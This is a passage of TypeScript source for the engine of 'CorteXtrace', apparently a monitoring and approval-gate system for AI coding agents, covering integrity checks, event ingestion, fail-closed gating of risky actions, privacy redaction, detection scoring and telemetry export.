      const cfg = JSON.parse(readFileSync(f, 'utf8')) as { root: string; signed: never; publisher_pem: string };
      const manifest = verifyManifest(cfg.signed, createPublicKey(cfg.publisher_pem));
      if (!manifest) throw new Error('the integrity manifest signature is invalid');
      this.selfIntegrity = new IntegrityMonitor({ root: cfg.root, manifest, configFile: this.config.path, stateFile: join(dir, 'integrity-state.json'), onChange: (r) => this.onIntegrity(r) });
      this.config.onChange(() => this.selfIntegrity?.rebaselineConfig());
      this.selfIntegrity.start();
      const hb = setInterval(() => { try { heartbeat(dir); } catch { /* watchdog dir missing */ } }, 5_000);
      hb.unref();
      this.timers.push(hb);
    } catch (e) {
      // an unreadable or forged manifest is itself a failed check: fail closed
      this.selfIntegrity = new IntegrityMonitor({ root: dir, manifest: { version: 1, created_at: 0, files: { 'integrity.json': '0'.repeat(64) } }, onChange: (r) => this.onIntegrity(r) }).start();
      this.log.error('integrity', 'manifest unusable', { error: (e as Error).message });
    }
  }

  private onIntegrity(r: IntegrityResult) {
    if (this.stopped) return;
    const sys = { type: 'system' as const, id: 'self-protect', role: null, via: 'engine' };
    if (r.ok) { this.audit.append({ actor: sys, action: 'integrity.restored', category: 'protection', target: 'engine', after: { severity: 'INFO' } }); return; }
    this.audit.append({ actor: sys, action: 'integrity.failed', category: 'protection', target: 'engine', reason: r.findings.map((f) => `${f.component}: ${f.detail}`).join('; '), after: { severity: 'CRITICAL', findings: r.findings } });
    this.raiseSystemAlert('integrity.failed', 'CorteXtrace failed its integrity check', `${r.findings.map((x) => `${x.component} (${x.detail})`).join(', ')}. Risky agent actions are refused until this is repaired.`, 'CRITICAL');
    for (const x of r.findings) this.enqueue({ event_type: 'integrity_failed', source: 'engine', agent_type: 'cortextrace', adapter_id: 'cortextrace', session_id: null, severity: 'CRITICAL', payload: { component: x.component.slice(0, 64), expected_sha256: x.expected && /^[0-9a-f]{64}$/.test(x.expected) ? x.expected : null, actual_sha256: x.actual && /^[0-9a-f]{64}$/.test(x.actual) ? x.actual : null, detail: x.detail } } as never);
  }

  async stop(onStep: (step: string) => void = () => {}) {
    // Each step reports its duration, so a slow shutdown names its cause (the app bounds the whole stop at 15 s).
    let t0 = Date.now();
    const done = (name: string) => { const now = Date.now(); onStep(`engine ${name} ${now - t0} ms`); t0 = now; };
    this.stopped = true;
    // Held gate actions resolve first, and their records are written before anything is flushed or closed.
    this.sensor.stop();
    this.gate.shutdown();
    this.adv.stopAll();
    await new Promise((r) => setImmediate(r));
    done('gate');
    this.fleetLink?.stop();
    this.selfIntegrity?.stop();
    done('fleet+integrity');
    // Leases end with the engine: dynamic credentials are revoked at the vault (bounded: a slow vault cannot hold shutdown).
    await Promise.race([this.hub.shutdown().catch(() => {}), new Promise((r) => setTimeout(r, 5000).unref())]);
    done('hub');
    for (const t of this.timers) clearInterval(t);
    this.timers = [];
    this.supervisor?.stop();
    done('supervisor');
    await this.connectors.stop();
    done('connectors');
    if (this.flushTimer) clearTimeout(this.flushTimer);
    await this.flush();
    done('flush');
    try { this.audit.anchor(); } catch (e) { this.log.warn('audit', 'final anchor failed', { error: (e as Error).message }); }
    done('anchor');
    this.store.close();
    done('store');
  }

  // ---------- ingest ----------
  enqueue(e: Pending) {
    this.metrics.inc('events.received');
    if (this.cfg().monitoring.paused) {
      this.metrics.inc('events.paused_discarded');
      return;
    }
    if (!this.gov.allows(e.event_type)) {
      // Consent gate: nothing that needs consent is recorded before it is given or after it is withdrawn.
      this.metrics.inc('events.consent_withheld');
      return;
    }
    if (this.queue.length >= QUEUE_LIMIT) {
      // Backpressure: shed load instead of growing memory without bound; drops are visible in System Health.
      this.metrics.inc('events.dropped');
      return;
    }
    this.queue.push(e);
    if (this.queue.length >= BATCH) void this.flush();
    else if (!this.flushTimer) this.flushTimer = setTimeout(() => void this.flush(), 200);
  }

  async handleHook(adapterId: string, eventName: string, payload: Record<string, unknown>, signal?: AbortSignal): Promise<{ accepted: number; response: unknown; gate: GateResult[] }> {
    const adapter = this.registry.get(adapterId);
    if (!adapter?.normalizeHook) throw new HttpError(404, `unknown adapter ${adapterId}`);
    const inputs = this.registry.guard(adapterId, () => adapter.normalizeHook!(eventName, payload), null);
    if (!inputs) throw new HttpError(422, 'adapter could not normalize payload');
    const gated = adapter.gatedHooks?.includes(eventName) ?? false;
    let decision: HookDecision | null = null;
    const results: GateResult[] = [];
    for (const i of inputs) {
      const pending: Pending = { ...i, adapter_id: adapterId };
      const preview = this.buildEvent(pending);
      const gating = gated && this.cfg().features.gate;
      const blocking = gating && gateModeFor(this.cfg(), adapterId) !== 'observe';
      if (gating && !preview) {
        // Fail closed (principle 4): a pre-execution hook whose action cannot be validated is not an allowed action.
        this.metrics.inc('gate.invalid_denied');
        if (blocking) decision = { decision: 'deny', reason: 'Cortextrace could not validate this action; blocked' };
      }
      const req = preview && gated ? actionFromEvent(preview.event) : null;
      if (preview && gating && (preview.event.security_labels.includes(TRUNCATED) || (req && req.target.length > ACTION_TARGET_MAX))) {
        // Never decide on a cut-down action: a safe prefix padded past the limit would hide what really runs (red team).
        // Deny in ask/enforce, HIGH alert in every mode; the event is still stored (truncated for storage only).
        this.metrics.inc('gate.oversized_denied');
        this.raiseSystemAlert('gate.oversized_field', 'Gated action with an over-long field',
          `A ${preview.event.event_type} from ${adapterId} had a field longer than its limit, so it could not be checked in full${blocking ? ' and was blocked' : ''}.`,
          'HIGH', preview.event.session_id, adapterId);
        if (blocking) {
          decision = { decision: 'deny', reason: 'Cortextrace blocked this action: a field is longer than the limit it can check' };
          pending.decision = 'deny';
        }
      } else if (preview) {
        if (req) {
          // Pre-execution gate (item 1): waits here for held actions; the agent's hook waits with us.
          const r = await this.gateDecide({ ...req, device_id: this.deviceId }, { event: preview.event, signal, event_id: preview.event.event_id });
          results.push(r);
          pending.event_id = preview.event.event_id;
          pending.decision = r.decision;
          if (r.decision !== 'allow') decision = { decision: r.decision, reason: r.reason };
        } else {
          // Not a gated action: v1 require_approval policies still answer through the agent's own prompt.
          const hits = evaluatePolicies(effectivePolicies(this.cfg()), preview.event).filter((p) => p.mode === 'require_approval');
          if (hits.length) decision = { decision: 'ask', reason: hits.map((h) => h.name).join('; ') };
        }
      }
      this.enqueue(pending);
    }
    this.registry.noteEvent(adapterId);
    const response = decision && adapter.hookResponse ? this.registry.guard(adapterId, () => adapter.hookResponse!(eventName, decision), null) : null;
    return { accepted: inputs.length, response, gate: results };
  }

  /** POST /api/v2/gate/decide: an action submitted directly (SDK, scripts). Identity fields are engine-assigned. */
  /** Item 3: approver metrics for a period (median time to decide, decisions per approver, auto-timeouts, escalations). */
  approvalMetrics(from = 0, to = Date.now()) { return approverMetrics(this.gate.approvals.rows(from, to)); }
  /** Item 3.4: ask the requester a question; the escalation and expiry clock pauses for up to 10 minutes. */
  askApprovalInfo(id: string, question: string, ctx: ChangeContext) { return this.gate.askInfo(id, question, ctx); }
  answerApprovalInfo(id: string, answer: string) { return this.gate.answerInfo(id, answer); }

  decideAction(input: unknown, signal?: AbortSignal) {
    const parsed = actionRequestSchema.safeParse(input);
    if (!parsed.success && parsed.error.issues.some((i) => i.code === 'too_big')) {
      this.raiseSystemAlert('gate.oversized_field', 'Gated action with an over-long field', 'An action submitted to /gate/decide had a field longer than its limit and was refused.', 'HIGH');
    }
    if (!parsed.success) throw new HttpError(422, parsed.error.issues.slice(0, 5).map((i) => `${i.path.join('.')}: ${i.message}`).join('; '));
    return this.gateDecide({ ...parsed.data, user_id: this.connectors.accounts.binding(parsed.data.session_id)?.user_id ?? null, device_id: this.deviceId, classification: null }, { signal });
  }

  /**
   * Restricted mode (WS-D): while consent is pending or withdrawn on a managed device, agents may run read-only
   * actions only. Nothing about the action is recorded (no consent to collect); a counter shows the volume.
   */
  private gateDecide(req: ActionInput, opts: Parameters<Gate['decide']>[1]): Promise<GateResult> {
    const why = this.cfg().features.gate ? this.gov.gateRestriction() : null;
    if (!why) return this.gate.decide(req, opts);
    const decision = isRisky(req.kind) ? 'deny' as const : 'allow' as const;
    this.metrics.inc(`gate.restricted_${decision}`);
    return Promise.resolve({ decision_id: randomUUID(), decision, would_decision: decision, decided_by: 'mode', mode: 'enforce', severity: 'INFO', risk_score: 0, rule_ids: [], policy_ids: [], reason: why, approval_id: null, latency_ms: 0 });
  }

  ingestApiEvents(items: Record<string, any>[]) {
    let n = 0;
    for (const it of items.slice(0, 5000)) {
      const agentType = typeof it.agent_type === 'string' ? it.agent_type.slice(0, 64) : 'custom';
      const adapterId = this.registry.get(agentType) ? agentType : this.registry.get(`custom.${agentType}`) ? `custom.${agentType}` : agentType;
      // v2 event types are engine-assigned: agents may not submit them (contract C-3).
      const input = typeof it.event_type === 'string' && isAgentEventType(it.event_type)
        ? genericEvent(it.event_type as any, it.event_type, { ...(it.payload ?? {}), session_id: it.session_id, cwd: it.workspace, correlation_id: it.correlation_id, pid: it.process_id })
        : null;
      if (!input) continue;
      input.source = it.source === 'synthetic' ? 'synthetic' : 'api';
      if (typeof it.timestamp === 'number') input.timestamp = it.timestamp;
      if (typeof it.duration_ms === 'number') input.duration_ms = it.duration_ms;
      if (typeof it.trace_id === 'string') input.trace_id = it.trace_id;
      if (typeof it.span_id === 'string') input.span_id = it.span_id;
      if (typeof it.parent_span_id === 'string') input.parent_span_id = it.parent_span_id;
      if (typeof it.agent_version === 'string') input.agent_version = it.agent_version;
      if (typeof it.severity === 'string' && (SEVERITIES as readonly string[]).includes(it.severity)) input.severity = it.severity as Severity;
      this.enqueue({ ...input, adapter_id: adapterId });
      n++;
    }
    return n;
  }

  handleOtlp(kind: 'logs' | 'traces' | 'metrics', body: unknown) {
    if (kind === 'metrics') {
      const pts = normalizeOtlpMetrics(body);
      const agg = new Map<string, number>();
      for (const p of pts) {
        const key = `${p.service}|${p.name}|${String(p.attributes['type'] ?? p.attributes['token.type'] ?? p.attributes['model'] ?? '')}`;
        agg.set(key, (agg.get(key) ?? 0) + p.value);
      }
      for (const [key, v] of agg) {
        const prev = this.store.listInventory('otel_metric').find((r) => r.id === key);
        this.store.putInventory('otel_metric', key, { total: (prev?.total ?? 0) + v, service: key.split('|')[0], name: key.split('|')[1], kind: key.split('|')[2] });
      }
      return pts.length;
    }
    const groups = kind === 'logs' ? normalizeOtlpLogs(body) : normalizeOtlpTraces(body);
    let n = 0;
    for (const g of groups) {
      const adapter = this.registry.byOtlpService(g.service);
      const adapterId = adapter?.id ?? `otel.${g.service.toLowerCase().replace(/[^a-z0-9._-]/g, '-').slice(0, 40)}`;
      for (const e of g.events) { this.enqueue({ ...e, adapter_id: adapterId }); n++; }
      if (adapter) this.registry.noteEvent(adapter.id);
    }
    return n;
  }

  // ---------- pipeline ----------
  private resolveAgent(p: Pending) {
    const adapterId = p.agent_hint?.adapter_id ?? p.adapter_id ?? p.agent_type ?? 'unknown';
    const adapter = this.registry.get(adapterId);
    return {
      adapterId,
      agent_id: `${adapterId}@${HOST_ID}`,
      display: adapter?.displayName ?? FALLBACK_NAMES[adapterId] ?? adapterId,
      runtime: adapter?.runtime ?? (adapterId.startsWith('otel.') ? 'opentelemetry' : 'unknown'),
      executable: p.agent_hint?.executable ?? null,
    };
  }

  private buildEvent(p: Pending): { event: AgentEvent; agent: ReturnType<Engine['resolveAgent']> } | null {
    const agent = this.resolveAgent(p);
    const labels = new Set<string>(p.security_labels ?? []);
    this.adv.labelCanaryKeys(p.payload, labels); // fingerprints of canary keys, computed before redaction
    const extra = compileUserPatterns(this.cfg().privacy.custom_patterns);
    const payload = redactValue(p.payload ?? {}, labels, extra) as Record<string, unknown>;
    const { agent_hint: _h, adapter_id: _a, ...rest } = p;
    // Agent-supplied identifiers are cut to the schema limits for storage, and the event is labelled TRUNCATED so the gate
    // denies it instead of deciding on the cut-down value (an oversized id must never make the event disappear either).
    const cap = <T,>(v: T, n: number): T => {
      if (typeof v !== 'string' || v.length <= n) return v;
      labels.add(TRUNCATED);
      return v.slice(0, n) as T;
    };
    const workspace = p.workspace ? cap(p.workspace, 1024) : null;
    const candidate = makeEvent({
      ...rest,
      correlation_id: cap(rest.correlation_id, 200), agent_version: cap(rest.agent_version, 64), trace_id: cap(rest.trace_id, 64),
      span_id: cap(rest.span_id, 32), parent_span_id: cap(rest.parent_span_id, 32),
      agent_id: agent.agent_id,
      agent_type: agent.adapterId,
      session_id: cap(p.session_id, 200) ?? `agent:${agent.agent_id}`,
      workspace,
      payload,
      security_labels: [...labels],
    });
    const parsed = eventSchema.safeParse(candidate);
    if (!parsed.success) {
      this.metrics.inc('events.invalid');
      this.log.warn('pipeline', 'invalid event dropped', { issue: parsed.error.issues[0]?.message, type: p.event_type });
      return null;
    }
    this.connectors.annotate(parsed.data); // item 51: user_id is engine-assigned
    return { event: parsed.data, agent };
  }

  private isDuplicate(e: AgentEvent): boolean {
    const now = e.timestamp;
    const p = e.payload as Record<string, any>;
    if (e.event_type === 'command_execution' && typeof p.command === 'string') {
      const key = `${e.agent_type}|${p.command.trim().slice(0, 200)}`;
      if (e.source === 'hook' || e.source === 'otlp') {
        const seen = this.recentHookCommands.get(key);
        this.recentHookCommands.set(key, now);
        if (seen && e.source === 'otlp' && now - seen < 10_000) return true;
      } else if (e.source === 'process') {
        // A shell spawned for a hook-reported command shows up in the process snapshot; match on the command text.
        for (const [k, t] of this.recentHookCommands) {
          if (now - t > 30_000) continue;
          const cmd = k.slice(e.agent_type.length + 1);
          if (k.startsWith(`${e.agent_type}|`) && cmd.length > 3 && p.command.includes(cmd.slice(0, 60))) return true;
        }
      }
    }
    if ((e.event_type === 'file_modified' || e.event_type === 'file_created') && typeof p.path === 'string' && e.source !== 'filesystem') {
      this.recentFilePaths.set(normPath(p.path), now);
    }
    if (e.source === 'otlp' && ['tool_result', 'mcp_call', 'prompt_observed'].includes(e.event_type)) {
      const key = `${e.session_id}|${e.event_type}|${p.tool_name ?? ''}|${Math.floor(now / 3000)}`;
      if (this.recentKeys.has(key)) return true;
    }
    if (e.source === 'hook' && ['tool_result', 'mcp_call', 'prompt_observed'].includes(e.event_type)) {
      this.recentKeys.set(`${e.session_id}|${e.event_type}|${p.tool_name ?? ''}|${Math.floor(now / 3000)}`, now);
    }
    return false;
  }

  wasRecentlyReported(path: string) {
    const t = this.recentFilePaths.get(normPath(path));
    return t != null && Date.now() - t < 5000;
  }

  private minimize(e: AgentEvent) {
    const priv = this.gov.effectivePrivacy(this.cfg());
    const p = e.payload as Record<string, any>;
    if (typeof p.prompt === 'string') {
      p.prompt_length ??= p.prompt.length;
      p.prompt_sha256 = createHash('sha256').update(p.prompt).digest('hex').slice(0, 16);
      if (priv.prompts === 'metadata') delete p.prompt;
    }
    if (p.output !== undefined) {
      const text = typeof p.output === 'string' ? p.output : JSON.stringify(p.output);
      p.output_length ??= text?.length ?? 0;
      if (priv.tool_output === 'metadata') delete p.output;
      else p.output = truncate(text ?? '', 2048);
    }
    if (priv.command_lines === 'metadata' && typeof p.command === 'string') {
      const parts = p.command.trim().split(/\s+/);
      p.command = `${parts[0]} …(${parts.length - 1} args)`;
    }
    if (p.raw !== undefined) delete p.raw;
  }

  /** Drains the queue. Concurrent callers wait for the in-flight drain instead of returning early. */
  async flush(): Promise<void> {
    if (this.flushTimer) { clearTimeout(this.flushTimer); this.flushTimer = null; }
    while (this.flushing) await this.flushing;
    if (!this.queue.length) return;
    this.flushing = this.drain();
    try {
      await this.flushing;
    } finally {
      this.flushing = null;
    }
    if (this.queue.length) return this.flush();
  }

  private async drain() {
    {
      while (this.queue.length) {
        const batch = this.queue.splice(0, BATCH);
        const t0 = performance.now();
        try {
          this.processBatch(batch);
        } catch (e) {
          // A failed batch is logged and counted; the pipeline keeps running for later batches.
          this.metrics.inc('events.batch_failures');
          this.metrics.inc('events.dropped', batch.length);
          this.log.error('pipeline', 'batch failed', { error: (e as Error).message, size: batch.length });
        }
        this.metrics.time('pipeline.batch', performance.now() - t0);
        await new Promise((r) => setImmediate(r));
      }
    }
  }

  private processBatch(batch: Pending[]) {
    const events: (AgentEvent & { summary: string })[] = [];
    const detections: Detection[] = [];
    const alerts: AlertRow[] = [];
    const agents = new Map<string, { agent: ReturnType<Engine['resolveAgent']>; e: AgentEvent }>();
    const detectT0 = performance.now();

    for (const p of batch) {
      const built = this.buildEvent(p);
      if (!built) continue;
      const { event: e, agent } = built;
      if (this.isDuplicate(e)) { this.metrics.inc('events.deduplicated'); continue; }
      this.trackToolDuration(e);
      this.trackHookWorkspace(e);

      const extra = this.supply.onEvent(e);
      const out = this.detector.analyze(e);
      if (extra.length) out.detections.push(...extra);
      try { out.detections.push(...this.adv.analyze(e, out.detections)); } catch (err) { this.log.error('detection', 'advanced detection failed', { error: (err as Error).message }); }
      this.exposure(e, out.detections);
      if (out.detections.length) {
        const top = out.detections.reduce((a, b) => (severityRank(b.severity) > severityRank(a.severity) ? b : a));
        e.severity = severityRank(top.severity) > severityRank(e.severity) ? top.severity : e.severity;
        e.security_labels = [...new Set([...e.security_labels, ...out.detections.map((d) => d.rule_id)])].slice(0, 64);
        e.risk_score = Math.min(100, Math.max(...out.detections.map((d) => ({ INFO: 0, LOW: 10, MEDIUM: 30, HIGH: 60, CRITICAL: 90 })[d.severity] * d.confidence)));
      }
      // item 24: ATT&CK / ATLAS ids are engine-assigned from the rules that fired (never taken from ingest)
      e.attack = attackIds(out.detections.map((d) => d.rule_id), out.detections.flatMap((d) => d.attack ?? []));
      this.minimize(e);
      const withSummary = { ...e, summary: summaryOf(e) };
      events.push(withSummary);
      agents.set(e.agent_id, { agent, e });

      for (const d of out.detections) {
        detections.push(d);
        if (d.severity === 'INFO') continue;
        const detEvent = makeEvent({
          event_type: d.classification === 'policy_violation' ? 'policy_violation' : 'security_detection', source: 'engine',
          timestamp: e.timestamp, agent_id: e.agent_id, agent_type: e.agent_type, session_id: e.session_id, workspace: e.workspace,
          process_id: e.process_id, severity: d.severity, correlation_id: e.event_id, risk_score: e.risk_score, attack: attackIds([d.rule_id], d.attack ?? []), classification: e.classification,
          payload: { detection_id: d.detection_id, rule_id: d.rule_id, rule_name: d.rule_name, reason: d.reason, evidence: d.evidence, classification: d.classification, confidence: d.confidence, ...(d.detection_type ? { detection_type: d.detection_type, details: d.details } : {}), ...(this.supply.detectionDetails.get(d.detection_id) ?? {}) },
          security_labels: [d.rule_id],
        });
        events.push({ ...detEvent, summary: d.rule_name });
      }
    }
    this.metrics.time('detection.batch', performance.now() - detectT0);

    const dbT0 = performance.now();
    this.store.tx(() => {
      for (const { agent, e } of agents.values()) {
        this.store.upsertAgent({
          agent_id: agent.agent_id, agent_type: agent.adapterId, display_name: agent.display, version: e.agent_version, runtime: agent.runtime,
          executable: agent.executable, first_seen: e.timestamp, last_seen: e.timestamp, trust: 'unknown', installed: false,
          running: e.event_type !== 'agent_stopped' && (e.source !== 'process' || this.isAgentRunning(agent.adapterId)),
        });
        // agents that report through the SDK or the ingest API get an SDK badge in the Agents screen (item 35)
        if (e.source === 'api') this.store.db.prepare("UPDATE agents SET meta = json_set(meta, '$.sdk', 1) WHERE agent_id = ?").run(agent.agent_id);
      }
      this.store.insertEvents(events);
      const sessionCounts = new Map<string, { e: AgentEvent; n: number; first: number; last: number }>();
      for (const e of events) {
        if (!e.session_id) continue;
        const s = sessionCounts.get(e.session_id);
        if (s) { s.n++; s.first = Math.min(s.first, e.timestamp); s.last = Math.max(s.last, e.timestamp); if (!s.e.workspace && e.workspace) s.e = e; }
        else sessionCounts.set(e.session_id, { e, n: 1, first: e.timestamp, last: e.timestamp });
      }
      for (const [sid, s] of sessionCounts) {
        this.store.touchSession({ session_id: sid, agent_id: s.e.agent_id, agent_type: s.e.agent_type, process_id: s.e.process_id, workspace: s.e.workspace, user: userName(), started_at: s.first, last_activity: s.last }, s.n);
      }
      for (const e of events) {
        if (e.event_type !== 'session_completed' || !e.session_id) continue;
        this.store.endSession(e.session_id, e.timestamp);
        this.gate.sessionEnded(e.session_id);
        const sid = e.session_id;
        queueMicrotask(() => { if (!this.stopped) void this.hub.closeSession(sid, 'session_end').catch(() => {}); });
      }
      for (const d of detections) {
        this.store.insertDetection(d);
        if (d.session_id) this.dirtySessions.add(d.session_id);
        this.dirtyAgents.add(d.agent_id);
        const outcome = this.alerts.process(d);
        if (outcome?.created) alerts.push(outcome.alert);
      }
      for (const sid of this.dirtySessions) {
        // ponytail: recomputed from the 500 most recent detections; repeats are capped so older ones rarely change the score
        const risk = computeRisk(this.store.queryDetections({ session_id: sid, limit: 500 }), this.cfg().risk.thresholds, this.sensitiveBefore());
        this.store.setSessionRisk(sid, risk.score, risk);
      }
      this.dirtySessions.clear();
    });
    this.metrics.time('storage.batch', performance.now() - dbT0);
    this.metrics.inc('events.stored', events.length);
    this.metrics.inc('detections.total', detections.length);
    this.exportOtlp(events);
    if (events.length || detections.length) this.emit('batch', { events, detections, alerts } satisfies StreamBatch);
  }

  private isAgentRunning(adapterId: string) {
    return !this.tracker || [...this.tracker.roots.values()].some((r) => r.adapter_id === adapterId);
  }

  private trackToolDuration(e: AgentEvent) {
    if (!e.correlation_id) return;
    if (e.event_type !== 'tool_result') {
      this.toolStarts.set(e.correlation_id, e.timestamp);
      if (this.toolStarts.size > 20_000) this.toolStarts.clear();
    } else if (e.duration_ms == null) {
      const t = this.toolStarts.get(e.correlation_id);
      if (t != null) { e.duration_ms = Math.max(0, e.timestamp - t); this.toolStarts.delete(e.correlation_id); }
    }
  }

  private trackHookWorkspace(e: AgentEvent) {
    if ((e.source === 'hook' || e.source === 'api') && e.workspace && e.session_id) {
      this.hookSessionWorkspaces.set(e.session_id, { workspace: e.workspace, hint: { adapter_id: e.agent_type, executable: null, confidence: 1 }, last: e.timestamp });
      if (this.hookSessionWorkspaces.size > 500) {
        const oldest = [...this.hookSessionWorkspaces].sort((a, b) => a[1].last - b[1].last).slice(0, 100);
        for (const [k] of oldest) this.hookSessionWorkspaces.delete(k);
      }
    }
  }

  watchTargets(): WatchTarget[] {
    const targets: WatchTarget[] = [];
    const cutoff = Date.now() - 30 * 60_000;
    for (const [sid, s] of [...this.hookSessionWorkspaces].sort((a, b) => b[1].last - a[1].last)) {
      if (s.last >= cutoff) targets.push({ workspace: s.workspace, session_id: sid, agent_hint: s.hint });
    }
    for (const r of this.tracker?.roots.values() ?? []) {
      if (r.cwd) targets.push({ workspace: r.cwd, session_id: r.session_id, agent_hint: { adapter_id: r.adapter_id, executable: r.exe, confidence: r.confidence } });
    }
    return targets;
  }

  // ---------- periodic ----------
  discoverInstalled() {
    const now = Date.now();
    for (const { adapter, paths } of this.registry.installed(this.home)) {
      this.store.upsertAgent({
        agent_id: `${adapter.id}@${HOST_ID}`, agent_type: adapter.id, display_name: adapter.displayName, version: null, runtime: adapter.runtime,
        executable: null, first_seen: now, last_seen: 0, trust: 'unknown', installed: true, running: this.tracker ? this.isAgentRunning(adapter.id) : false,
        meta: { install_paths: paths, capabilities: adapter.capabilities },
      });
    }
    if (this.tracker) {
      for (const a of this.store.listAgents()) {
        const running = this.isAgentRunning(a.agent_type);
        if (a.running !== running) this.store.setAgentRunning(a.agent_id, running);
      }
    }
    const servers = this.registry.guard('mcp-inventory', () => scanMcpConfigs(this.home), []);
    for (const s of servers) this.store.putInventory('mcp_server', s.id, s);
    this.detector.setKnownMcpServers(servers.map((s) => s.name));
  }

  /** Applies the retention settings. A person asking for it (desktop button) is recorded with their reason, even when nothing was old enough to delete. */
  retention(ctx: ChangeContext = SYSTEM_CHANGE) {
    const r = this.cfg().retention;
    try { this.adv.snaps.gc(); } catch (e) { this.log.warn('rollback', 'snapshot cleanup failed', { error: (e as Error).message }); }
    if (this.gov.backups.held()) {
      // Legal hold (item 81): deletion pauses for the held subjects; on an endpoint that is this device's data.
      this.log.info('storage', 'retention paused by a legal hold');
      return;
    }
    const deleted = this.store.applyRetention(r.days, r.max_events);
    if (deleted || ctx !== SYSTEM_CHANGE) {
      this.log.info('storage', 'retention applied', { deleted });
      this.audit.append({ actor: ctx.actor, action: 'retention.applied', category: 'data_lifecycle', target: 'events', after: { deleted, days: r.days, max_events: r.max_events }, reason: ctx.reason ?? null });
    }
  }

  integrity() {
    const c = this.store.integrityCheck();
    this.health.db_ok = c.ok;
    this.health.db_detail = c.detail;
    if (!c.ok) this.log.error('storage', 'integrity check failed', { detail: c.detail });
    return c;
  }

  /** Item 16: the highest label a session had touched when a detection was made. Sessions are looked up once per run, and only for exfiltration findings. */
  private sensitiveBefore() {
    const seen = new Map<string, ReturnType<Store['sensitiveReads']>>();
    return (d: Detection) => {
      if (!d.session_id) return null;
      let reads = seen.get(d.session_id);
      if (!reads) seen.set(d.session_id, (reads = this.store.sensitiveReads(d.session_id)));
      const before = reads.filter((r) => r.ts <= d.timestamp).map((r) => r.classification);
      return before.includes('restricted') ? 'restricted' : before[0] ?? null;
    };
  }

  /** Detections the engine raises itself count in the session and agent scores like those of the rules. */
  private recordDetection(d: Detection) {
    this.store.insertDetection(d);
    if (d.session_id) this.dirtySessions.add(d.session_id);
    this.dirtyAgents.add(d.agent_id);
    this.alerts.process(d);
  }

  private recomputeAgentRisk() {
    const since = Date.now() - 24 * 3600_000;
    for (const id of this.dirtyAgents) {
      this.store.setAgentRisk(id, computeRisk(this.store.queryDetections({ agent_id: id, from: since, limit: 5000 }), this.cfg().risk.thresholds, this.sensitiveBefore()).score);
    }
    this.dirtyAgents.clear();
  }

  private sample() {
    const m = this.metrics.snapshot();
    const stored = m.counters['events.stored'] ?? 0;
    const dropped = m.counters['events.dropped'] ?? 0;
    this.samples.push({
      ts: Date.now(), events: stored - this.lastSampleEvents, dropped: dropped - this.lastSampleDropped, queue: this.queue.length,
      cpu: m.cpu_percent, rss: m.rss_mb, ingest_p95: Math.round((m.latency['pipeline.batch']?.p95 ?? 0) * 10) / 10,
    });
    this.lastSampleEvents = stored;
    this.lastSampleDropped = dropped;
    if (this.samples.length > 360) this.samples.shift();
  }

  private exportOtlp(events: AgentEvent[]) {
    const c = this.cfg().export;
    if (!c.otlp_endpoint) return;
    this.otlpExportBuffer.push(...events);
    if (this.otlpExportBuffer.length < 200 && events.length) return;
    const batch = this.otlpExportBuffer.splice(0, 5000);
    const body = {
      resourceLogs: [{
        resource: { attributes: [{ key: 'service.name', value: { stringValue: 'cortextrace' } }, { key: 'host.id', value: { stringValue: HOST_ID } }] },
        scopeLogs: [{
          scope: { name: 'cortextrace', version: VERSION },
          logRecords: batch.map((e) => ({
            timeUnixNano: `${e.timestamp}000000`, severityText: e.severity, severityNumber: 9 + severityRank(e.severity) * 4,
            body: { stringValue: e.event_type }, traceId: e.trace_id ?? undefined, spanId: e.span_id ?? undefined,
            attributes: Object.entries({ 'event.name': `cortextrace.${e.event_type}`, 'agent.id': e.agent_id, 'agent.type': e.agent_type, 'session.id': e.session_id ?? '', 'event.id': e.event_id, 'event.source': e.source, 'risk.score': e.risk_score, labels: e.security_labels.join(','), payload: JSON.stringify(e.payload) })
              .map(([key, v]) => ({ key, value: typeof v === 'number' ? { doubleValue: v } : { stringValue: String(v) } })),
          })),
        }],
      }],
    };
    fetch(new URL('/v1/logs', c.otlp_endpoint), { method: 'POST', headers: { 'content-type': 'application/json', ...c.otlp_headers }, body: JSON.stringify(body), signal: AbortSignal.timeout(10_000) })
      .then((r) => { if (!r.ok) this.metrics.inc('export.otlp_failures'); else this.metrics.inc('export.otlp_events', batch.length); })
      .catch(() => this.metrics.inc('export.otlp_failures'));
  }

  // ---------- queries used by API + UI ----------
  private overviewCache: { key: string; at: number; value: ReturnType<Engine['computeOverview']> } | null = null;

  // ponytail: 10 s result cache keyed on 15 s-rounded range; aggregates can take ~2 s at >200k events in range. Materialised rollups if that grows.
  overview(from: number, to: number) {
    const key = `${Math.floor(from / 15_000)}|${Math.floor(to / 15_000)}`;
    const now = Date.now();
    if (this.overviewCache?.key === key && now - this.overviewCache.at < 10_000) return this.overviewCache.value;
    const value = this.computeOverview(from, to);
    this.overviewCache = { key, at: now, value };
    return value;
  }

  private computeOverview(from: number, to: number) {
    const s = this.store;
    const bucket = pickBucket(to - from);
    const count = (types: string[]) => s.countEvents({ from, to, types });
    const activeSince = Date.now() - 15 * 60_000;
    const sessions = s.listSessions({ active_since: from, limit: 5000 });
    const agents = s.listAgents();
    const detectionCounts = s.detectionCounts(from);
    const bySeverity = (rank: number) => detectionCounts.filter((d) => d.severity === rank).reduce((a, d) => a + d.n, 0);
    const riskBuckets = { none: 0, low: 0, medium: 0, high: 0, critical: 0 } as Record<string, number>;
    const t = this.cfg().risk.thresholds;
    for (const x of sessions) {
      const r = x.risk_score as number;
      riskBuckets[r >= t.critical ? 'critical' : r >= t.high ? 'high' : r >= t.medium ? 'medium' : r >= t.low ? 'low' : 'none']!++;
    }
    const minutes = Math.max(1, (Math.min(to, Date.now()) - from) / 60_000);
    const total = s.countEvents({ from, to });
    return {
      range: { from, to, bucket_ms: bucket },
      kpis: {
        active_agents: agents.filter((a) => a.running || (a.last_seen as number) >= activeSince).length,
        known_agents: agents.length,
        active_sessions: sessions.filter((x) => (x.last_activity as number) >= activeSince && !x.ended_at).length,
        sessions: sessions.length,
        events: total,
        events_per_minute: Math.round((total / minutes) * 10) / 10,
        commands: count(['command_execution']),
        files_modified: count(['file_modified', 'file_created', 'file_deleted']),
        tools: count(['tool_call', 'tool_result', 'mcp_call']),
        mcp_calls: count(['mcp_call']),
        network: count(['network_connection_metadata']),
        detections: detectionCounts.filter((d) => d.severity > 0).reduce((a, d) => a + d.n, 0),
        critical: bySeverity(4),
        high: bySeverity(3),
        open_alerts: s.countAlerts('open', from),
      },
      activity: s.timeseries(from, to, bucket, 'agent_type'),
      severity_series: s.timeseries(from, to, bucket, 'severity', ['security_detection', 'policy_violation']),
      risk_distribution: riskBuckets,
      agent_distribution: s.countBy('agent_type', from, to),
